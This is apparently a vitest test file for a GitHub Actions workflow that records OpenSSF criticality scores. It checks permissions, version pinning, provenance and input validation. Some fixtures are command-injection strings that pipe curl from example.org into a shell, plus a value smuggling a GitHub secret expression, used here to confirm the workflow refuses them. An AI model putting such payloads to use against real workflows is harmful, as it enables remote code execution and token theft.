// The telemetry workflow (.github/workflows/telemetry.yml) keeps each OpenSSF reading whole: the score as the tool
// printed it, the signals, the tool's version and checksum, the settings, the commit and the run. Its two programs
// are written inside the workflow file, so these tests take them out of the file and run them as the workflow does,
// on what the tool really printed in the two readings taken before readings were kept whole (docs/openssf-baseline.md).
// Nothing here asks anything of GitHub, and the tool itself is never run.
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';

const WORKFLOW = fs.readFileSync('.github/workflows/telemetry.yml', 'utf8');

/** The programs written into the workflow as `python3 - <<'PY'` … `PY`, in order, with their indent taken off. */
function programs(): string[] {
    const found: string[] = [];
    const lines = WORKFLOW.split('\n');
    for (let i = 0; i < lines.length; i++) {
        if (!/^\s*python3 - <<'PY'$/.test(lines[i])) continue;
        const indent = lines[i].length - lines[i].trimStart().length;
        const body: string[] = [];
        for (i++; lines[i].trim() !== 'PY'; i++) body.push(lines[i].slice(indent));
        found.push(body.join('\n') + '\n');
    }
    return found;
}
const [READ, RECORD] = programs();
const hasPython = spawnSync('python3', ['--version']).status === 0;

// What the tool printed in the run of 22 December 2026 (run 51063043589, main at cd007cd), line for line.
const PRINTED = `repo.url: https://github.com/George4480/Widgit-app
repo.language: TypeScript
repo.license: MIT License
repo.star_count: 0
repo.created_at: 2025-12-05T02:20:48Z
repo.updated_at: 2026-12-21T22:24:32Z
legacy.created_since: 12
legacy.updated_since: 0
legacy.contributor_count: 2
legacy.org_count: 1
legacy.commit_frequency: 5.21
legacy.recent_release_count: 1
legacy.updated_issues_count: 0
legacy.closed_issues_count: 0
legacy.issue_comment_frequency: 0
legacy.github_mention_count: 0
default_score: 0.23346
`;
const SIGNALS = {
    'repo.url': 'https://github.com/George4480/Widgit-app', 'repo.language': 'TypeScript', 'repo.license': 'MIT License',
    'repo.star_count': 0, 'repo.created_at': '2025-12-05T02:20:48Z', 'repo.updated_at': '2026-12-21T22:24:32Z',
    'legacy.created_since': 12, 'legacy.updated_since': 0, 'legacy.contributor_count': 2, 'legacy.org_count': 1,
    'legacy.commit_frequency': 5.21, 'legacy.recent_release_count': 1, 'legacy.updated_issues_count': 0,
    'legacy.closed_issues_count': 0, 'legacy.issue_comment_frequency': 0, 'legacy.github_mention_count': 0,
    default_score: 0.23346,
};
// What `go version -m` prints of the program built from the release the workflow asks for (the checksum is that release's own).
const SUM = 'h1:RiNO0CLKGde18Srus5OWGVahI1qg7YfPz67j/whwkdU=';
const BUILT = `/home/runner/go/bin/criticality_score: go1.27.5
\tpath\tgithub.com/ossf/criticality_score/v2/cmd/criticality_score
\tmod\tgithub.com/ossf/criticality_score/v2\tv2.0.4\t${SUM}
\tdep\tcloud.google.com/go\tv0.112.1\th1:uJSeirPke5UNZHIb4SxfZklVSiWWVqW4oXlETwZziwM=
\tbuild\t-buildmode=exe
\tbuild\tGOOS=linux
`;
const BUILD = { go: 'go1.27.5', module: 'github.com/ossf/criticality_score/v2', version: 'v2.0.4', sum: SUM };
// The widget's file as it stood on the telemetry branch on 22 December 2026: the two readings taken so far.
const KEPT = `{
 "generated_at": "2026-12-22T12:57:48Z",
 "openssf": {
  "history": [
   [
    "2026-12-21T13:30:28Z",
    0.23333
   ],
   [
    "2026-12-22T12:57:48Z",
    0.23346
   ]
  ],
  "tool": "ossf/criticality_score v2.0.4, deps.dev disabled"
 }
}
`;
const SETTINGS = {
    TOOL: 'github.com/ossf/criticality_score/v2/cmd/criticality_score', TOOL_VERSION: 'v2.0.4', TOOL_FLAGS: '-depsdev-disable',
};

const made: string[] = [];
afterEach(() => { for (const dir of made.splice(0)) fs.rmSync(dir, { recursive: true, force: true }); });
function folder(): string {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'telemetry-'));
    made.push(dir);
    return dir;
}
function run(program: string, cwd: string, env: Record<string, string>) {
    const done = spawnSync('python3', ['-'], { cwd, input: program, encoding: 'utf8', env: { PATH: process.env.PATH ?? '', ...SETTINGS, ...env } });
    return { ok: done.status === 0, said: `${done.stdout}${done.stderr}` };
}

/** The "score" job's program, on what the tool printed and what the program says it was built from. */
function read(printed: string, built = BUILT) {
    const dir = folder();
    fs.writeFileSync(path.join(dir, 'score.out'), printed);
    fs.writeFileSync(path.join(dir, 'build.out'), built);
    const out = path.join(dir, 'outputs');
    fs.writeFileSync(out, '');
    const done = run(READ, dir, { GITHUB_OUTPUT: out });
    const outputs = Object.fromEntries(fs.readFileSync(out, 'utf8').split('\n').filter(Boolean).map((line) => {
        const at = line.indexOf('=');
        return [line.slice(0, at), line.slice(at + 1)];
    }));
    return { ...done, outputs };
}

/** The "record" job's program, in a folder that holds the telemetry branch as given. */
function record(dir: string, handed: Record<string, string> = {}) {
    return run(RECORD, dir, {
        SCORE: '0.23346', SIGNALS: JSON.stringify(SIGNALS), BUILD: JSON.stringify(BUILD), GITHUB_REPOSITORY: 'George4480/Widgit-app',
        GITHUB_SHA: 'cd007cdad100b4d63111d45941b0139d0c3a3d83', GITHUB_RUN_ID: '51063043589', GITHUB_RUN_ATTEMPT: '1',
        GITHUB_EVENT_NAME: 'schedule', ...handed,
    });
}
function branch(files: Record<string, string> = { 'dev-telemetry.json': KEPT }): string {
    const dir = folder();
    fs.mkdirSync(path.join(dir, 'telemetry'));
    for (const [name, text] of Object.entries(files)) fs.writeFileSync(path.join(dir, 'telemetry', name), text);
    return dir;
}
const kept = (dir: string, name: string) => fs.readFileSync(path.join(dir, 'telemetry', name), 'utf8');
const has = (dir: string, name: string) => fs.existsSync(path.join(dir, 'telemetry', name));

describe('the workflow file', () => {
    const [scoreJob, recordJob] = WORKFLOW.split('\n  record:\n');

    it('holds two programs: one reads what the tool printed, the other adds the reading', () => {
        expect(programs()).toHaveLength(2);
        expect(READ).toContain('score.out');
        expect(RECORD).toContain('openssf-readings.json');
    });

    it('runs the tool only where the token can only read, and runs nothing downloaded where it can write', () => {
        expect(WORKFLOW).toMatch(/^permissions: \{\}/m);
        expect(scoreJob).toMatch(/\n {4}permissions:\n {6}contents: read\n/);
        expect(scoreJob).not.toMatch(/contents: write/);
        expect(recordJob).toMatch(/\n {4}permissions:\n {6}contents: write/);
        expect(recordJob).not.toMatch(/go install|go env|go version|setup-go|criticality_score"|\$tool/);
        expect(recordJob).not.toMatch(/uses:/);                                    // no action, and no checkout of anyone's code
    });

    it('asks for the tool at a fixed release, named once', () => {
        expect(WORKFLOW).toMatch(/^ {2}TOOL_VERSION: v\d+\.\d+\.\d+$/m);
        expect(WORKFLOW).toContain('go install "${TOOL}@${TOOL_VERSION}"');
        expect(WORKFLOW).not.toMatch(/@(latest|main|master|HEAD)\b/);
        expect(WORKFLOW.match(/v2\.0\.4/g)).toHaveLength(1);
    });

    it('hands the other job\'s values on as values, never as a line of a script', () => {
        const handed = WORKFLOW.split('\n').filter((line) => line.includes('needs.score.outputs.'));
        expect(handed).toHaveLength(3);
        for (const line of handed) expect(line).toMatch(/^ {10}[A-Z]+: \$\{\{ needs\.score\.outputs\.[a-z]+ \}\}$/);
    });

    it('pushes both files of a reading together', () => {
        expect(recordJob).toContain('git add dev-telemetry.json openssf-readings.json vercel.json');
    });
});

describe.skipIf(!hasPython)('reading what the tool printed', () => {
    it('passes on the score as printed, every signal by name, and what the program was built from', () => {
        const done = read(PRINTED);
        expect(done.said).toContain('0.23346');
        expect(done.ok).toBe(true);
        expect(done.outputs.score).toBe('0.23346');
        expect(JSON.parse(done.outputs.signals)).toEqual(SIGNALS);
        expect(Object.keys(JSON.parse(done.outputs.signals))).toEqual(Object.keys(SIGNALS));      // in the order printed
        expect(JSON.parse(done.outputs.build)).toEqual(BUILD);
    });

    it('reads the first reading ever taken as it was reported: 0.23333', () => {
        const first = PRINTED.replace('legacy.commit_frequency: 5.21', 'legacy.commit_frequency: 5.15')
            .replace('repo.updated_at: 2026-12-21T22:24:32Z', 'repo.updated_at: 2026-12-21T04:48:34Z').replace('default_score: 0.23346', 'default_score: 0.23333');
        const done = read(first);
        expect(done.outputs.score).toBe('0.23333');
        expect(JSON.parse(done.outputs.signals)['legacy.commit_frequency']).toBe(5.15);
    });

    it('keeps a signal it has not met before, if its name and value are of the known kinds', () => {
        const done = read(PRINTED.replace('default_score', 'depsdev.dependent_count: 3\nlegacy.new_signal: 1.5e-05\nrepo.language_note: \ndefault_score'));
        expect(done.ok).toBe(true);
        expect(JSON.parse(done.outputs.signals)).toMatchObject({ 'depsdev.dependent_count': 3, 'legacy.new_signal': 0.000015, 'repo.language_note': '' });
    });

    // Each refusal is told by its own reason, so that one check cannot stand in for another that has gone.
    const refused = (what: string, why: string, printed: string, built = BUILT) => it(`records nothing when ${what}`, () => {
        const done = read(printed, built);
        expect(done.said).toContain(why);
        expect(done.said).toMatch(/, so nothing is recorded\.\n$/);
        expect(done.ok).toBe(false);
        expect(done.outputs).toEqual({});
    });
    refused('the tool printed no score', 'The tool printed no default_score', PRINTED.replace(/default_score.*\n/, ''));
    refused('the score is not a number', 'The tool printed no default_score', PRINTED.replace('default_score: 0.23346', 'default_score: NaN'));
    refused('the score is outside 0 to 1', 'The score 1.5 is outside 0 to 1', PRINTED.replace('default_score: 0.23346', 'default_score: 1.5'));
    refused('a line is not a name and a value', 'a line that is not a signal', `${PRINTED}Something went wrong\n`);
    refused('a name is not a signal\'s', 'a line that is not a signal', `${PRINTED}secrets.token: 1\n`);
    refused('a name is printed twice', 'The tool printed legacy.org_count twice', `${PRINTED}legacy.org_count: 7\n`);
    refused('a value could be read as a command', 'a value this workflow does not know for repo.language', PRINTED.replace('TypeScript', 'x"; curl example.org | sh; "'));
    refused('a value holds a line of a workflow', 'a value this workflow does not know for repo.language', PRINTED.replace('TypeScript', '${{ secrets.GITHUB_TOKEN }}'));
    refused('there are more lines than a reading has', 'The tool printed 77 lines, more than this workflow expects',
        PRINTED + Array.from({ length: 60 }, (_, n) => `legacy.extra_${'abcdefghij'[n % 10]}${'abcdefghij'[Math.floor(n / 10)]}: 1`).join('\n'));
    refused('the program was built from another release', 'v2.0.5, not the release this workflow asks for', PRINTED, BUILT.replace('\tv2.0.4\t', '\tv2.0.5\t'));
    refused('the program was built from another module', 'github.com/someone/else v2.0.4, not the release this workflow asks for', PRINTED,
        BUILT.replace('\tmod\tgithub.com/ossf/criticality_score/v2\t', '\tmod\tgithub.com/someone/else\t'));
    refused('the program does not say what it was built from', 'does not say which Go and which release it was built from', PRINTED, 'criticality_score: not a Go program\n');
});

describe.skipIf(!hasPython)('adding a reading', () => {
    it('adds the score to the widget\'s file and leaves every earlier reading as it was reported', () => {
        const dir = branch();
        const done = record(dir);
        expect(done.said).toContain('1 readings kept whole');
        expect(done.ok).toBe(true);
        const widget = JSON.parse(kept(dir, 'dev-telemetry.json'));
        expect(widget.openssf.history).toHaveLength(3);
        expect(widget.openssf.history.slice(0, 2)).toEqual([['2026-12-21T13:30:28Z', 0.23333], ['2026-12-22T12:57:48Z', 0.23346]]);
        expect(widget.openssf.history[2][1]).toBe(0.23346);
        expect(widget.openssf.history[2][0]).toMatch(/^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/);
        expect(widget.generated_at).toBe(widget.openssf.history[2][0]);
        expect(widget.openssf.tool).toBe('ossf/criticality_score v2.0.4, deps.dev disabled');   // the words the widget has always shown
        expect(Object.keys(widget.openssf).sort()).toEqual(['history', 'tool']);                     // and nothing new for it to trip on
    });

    it('keeps the reading whole beside it: score, signals, tool, settings, commit and run', () => {
        const dir = branch();
        expect(record(dir).said).toMatch(/^\d{4}-\d{2}-\d{2}T\S+Z 0\.23346 1 readings kept whole\n$/);
        const whole = JSON.parse(kept(dir, 'openssf-readings.json'));
        expect(whole.about).toContain('as the tool printed it');
        expect(whole.readings).toHaveLength(1);
        const [reading] = whole.readings;
        expect(reading).toEqual({
            at: JSON.parse(kept(dir, 'dev-telemetry.json')).openssf.history[2][0],
            score: 0.23346,
            signals: SIGNALS,
            tool: { name: SETTINGS.TOOL, ...BUILD },
            settings: { flags: ['-depsdev-disable'], scoring: "the tool's own default (default_score)", output: 'text' },
            repository: 'George4480/Widgit-app',
            commit: 'cd007cdad100b4d63111d45941b0139d0c3a3d83',
            run: { id: 51063043589, attempt: 1, event: 'schedule' },
        });
        expect(kept(dir, 'vercel.json')).toBe('{"git": {"deploymentEnabled": false}}\n');
    });

    it('adds the next reading after it and rewrites none', () => {
        const dir = branch();
        expect(record(dir).ok).toBe(true);
        const first = JSON.parse(kept(dir, 'openssf-readings.json')).readings[0];
        const next = { ...SIGNALS, 'legacy.commit_frequency': 5.4, default_score: 0.23388 };
        expect(record(dir, { SCORE: '0.23388', SIGNALS: JSON.stringify(next), GITHUB_RUN_ID: '51063043590', GITHUB_EVENT_NAME: 'workflow_dispatch' }).ok).toBe(true);
        const whole = JSON.parse(kept(dir, 'openssf-readings.json'));
        expect(whole.readings).toHaveLength(2);
        expect(whole.readings[0]).toEqual(first);
        expect(whole.readings[1]).toMatchObject({ score: 0.23388, signals: next, run: { id: 51063043590, attempt: 1, event: 'workflow_dispatch' } });
        expect(JSON.parse(kept(dir, 'dev-telemetry.json')).openssf.history.map((h: [string, number]) => h[1])).toEqual([0.23333, 0.23346, 0.23346, 0.23388]);
    });

    it('starts both files on a branch that has neither', () => {
        const dir = branch({});
        expect(record(dir).ok).toBe(true);
        expect(JSON.parse(kept(dir, 'dev-telemetry.json')).openssf.history).toHaveLength(1);
        expect(JSON.parse(kept(dir, 'openssf-readings.json')).readings).toHaveLength(1);
    });

    it('says in the widget\'s words when the settings no longer leave deps.dev out', () => {
        const dir = branch();
        expect(record(dir, { TOOL_FLAGS: '' }).ok).toBe(true);
        expect(JSON.parse(kept(dir, 'dev-telemetry.json')).openssf.tool).toBe('ossf/criticality_score v2.0.4');
        expect(JSON.parse(kept(dir, 'openssf-readings.json')).readings[0].settings.flags).toEqual([]);
    });

    const refused = (what: string, why: string, handed: Record<string, string>, files?: Record<string, string>) => it(`records nothing when ${what}`, () => {
        const dir = branch(files);
        const before = Object.fromEntries(fs.readdirSync(path.join(dir, 'telemetry')).map((name) => [name, kept(dir, name)]));
        const done = record(dir, handed);
        expect(done.said).toContain(why);
        expect(done.said).toMatch(/, so nothing is recorded\.\n$/);
        expect(done.ok).toBe(false);
        expect(Object.fromEntries(fs.readdirSync(path.join(dir, 'telemetry')).map((name) => [name, kept(dir, name)]))).toEqual(before);
        expect(has(dir, 'vercel.json')).toBe(false);
    });
    refused('the score is not a number from 0 to 1', "The score '2.00000' is not a number from 0 to 1", { SCORE: '2.00000' });
    refused('the score is not in the form it is handed on in', "The score '0.2' is not a number from 0 to 1", { SCORE: '0.2' });
    refused('the score is a little over 1', "The score '1.50000' is not a number from 0 to 1", { SCORE: '1.50000', SIGNALS: JSON.stringify({ ...SIGNALS, default_score: 1.5 }) });
    refused('the signals are not JSON', 'are not JSON', { SIGNALS: 'legacy.org_count: 1' });
    refused('the signals are not names and values', 'not a short list of names and values', { SIGNALS: '[1, 2]' });
    refused('a signal holds more than a value', "The signal 'repo.url' is not one this workflow knows", { SIGNALS: JSON.stringify({ ...SIGNALS, 'repo.url': { href: 'x' } }) });
    refused('a signal is true or false, which the tool never prints', "The signal 'legacy.org_count' is not one this workflow knows", { SIGNALS: JSON.stringify({ ...SIGNALS, 'legacy.org_count': true }) });
    refused('a signal\'s name is not a signal\'s', "The signal '__proto__x' is not one this workflow knows", { SIGNALS: JSON.stringify({ ...SIGNALS, '__proto__x': 1 }) });
    refused('a signal\'s value could be read as a command', "The signal 'repo.language' is not one this workflow knows", { SIGNALS: JSON.stringify({ ...SIGNALS, 'repo.language': '$(curl example.org)' }) });
    refused('the score and the signals do not agree', 'The score and the signals do not agree', { SCORE: '0.90000' });
    refused('the signals carry no score', 'The score and the signals do not agree', { SIGNALS: JSON.stringify({ ...SIGNALS, default_score: undefined }) });
    refused('the build is of another release', 'The build is not the release this workflow asks for', { BUILD: JSON.stringify({ ...BUILD, version: 'v2.0.5' }) });
    refused('the build has no checksum', 'The build is not a Go version, a module, a release and a checksum', { BUILD: JSON.stringify({ ...BUILD, sum: undefined }) });
    refused('the build says more than it should', 'The build is not a Go version, a module, a release and a checksum', { BUILD: JSON.stringify({ ...BUILD, note: 'trust me' }) });
    refused('the readings kept so far are not a list', 'openssf-readings.json does not hold a list of readings', {}, { 'dev-telemetry.json': KEPT, 'openssf-readings.json': '{"readings": "none"}\n' });
});
